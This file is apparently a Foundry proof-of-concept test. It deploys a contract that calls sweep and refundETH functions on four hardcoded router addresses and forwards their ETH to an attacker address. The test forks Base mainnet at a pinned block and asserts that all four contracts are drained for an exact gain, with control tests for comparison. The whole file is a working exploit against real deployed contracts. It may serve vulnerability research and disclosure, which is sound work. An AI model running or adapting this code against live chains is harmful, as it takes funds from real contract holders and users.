// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import "forge-std/Test.sol";

contract SweepBundleT {
    address constant R1 = 0x0A0E330AA98C3f45fE33e4d867766d6fE229a8f4;
    address constant R2 = 0x005E39c83E31353C5ADA724BFE6659fD63B78ccf;
    address constant R3 = 0x867d133E6E435FE1c7A3D79A2460BDc0af7d56bC;
    address constant R4 = 0xC4EfB1F5baB8E20779DD09e725FbD35eb838a740;
    constructor(address payable recipient) {
        _sweep(R1, recipient);
        _sweep(R2, recipient);
        (bool ok3,) = R3.call(abi.encodeWithSignature("refundETH()")); require(ok3,"R3");
        (bool ok4,) = R4.call(abi.encodeWithSignature("refundETH()")); require(ok4,"R4");
        uint256 b=address(this).balance; if(b>0){ (bool ok,)=recipient.call{value:b}(""); require(ok,"fwd"); }
    }
    function _sweep(address router,address recipient) internal {
        bytes memory commands=hex"04"; bytes[] memory inputs=new bytes[](1);
        inputs[0]=abi.encode(address(0),recipient,uint256(0));
        (bool ok,bytes memory ret)=router.call(abi.encodeWithSelector(bytes4(0xe57eb2b7),commands,inputs,uint128(0),address(0)));
        require(ok,string(ret));
    }
    receive() external payable {}
}
contract Ex407ForkTest is Test {
    address constant ATTACKER=address(0xBEEF);
    address constant R1=0x0A0E330AA98C3f45fE33e4d867766d6fE229a8f4;
    address constant R2=0x005E39c83E31353C5ADA724BFE6659fD63B78ccf;
    address constant R3=0x867d133E6E435FE1c7A3D79A2460BDc0af7d56bC;
    address constant R4=0xC4EfB1F5baB8E20779DD09e725FbD35eb838a740;
    address constant STUB=0x9784D79023A1C66f6959d1d147BfDA234577BFA1;
    uint256 constant PIN=77108343;
    function setUp() public { vm.createSelectFork(vm.envOr("FORK_URL", string("https://mainnet.base.org")), PIN); }
    function test_bundle_drains_all_four() public {
        uint256 beforeBal=ATTACKER.balance;
        vm.prank(ATTACKER);
        new SweepBundleT(payable(ATTACKER));
        uint256 gain=ATTACKER.balance-beforeBal;
        require(gain==1267137709898065,"gain mismatch");
        require(R1.balance==0 && R2.balance==0 && R3.balance==0 && R4.balance==0,"not all drained");
    }
    function test_stub_control_no_gain() public {
        uint256 beforeBal=ATTACKER.balance;
        vm.prank(ATTACKER);
        (bool ok,)=STUB.call(abi.encodeWithSignature("refundETH()"));
        require(ok,"stub call");
        require(ATTACKER.balance==beforeBal,"stub unexpectedly gained");
        require(STUB.balance==2504085300902155,"stub balance changed");
    }
    function test_direct_execute_negative_control_reverts() public {
        bytes memory callData=abi.encodeWithSignature("execute(bytes,bytes[])",hex"04",new bytes[](0));
        vm.prank(ATTACKER);
        (bool ok,)=R1.call(callData);
        require(!ok,"direct execute unexpectedly succeeded (ContractLocked control)");
    }
}
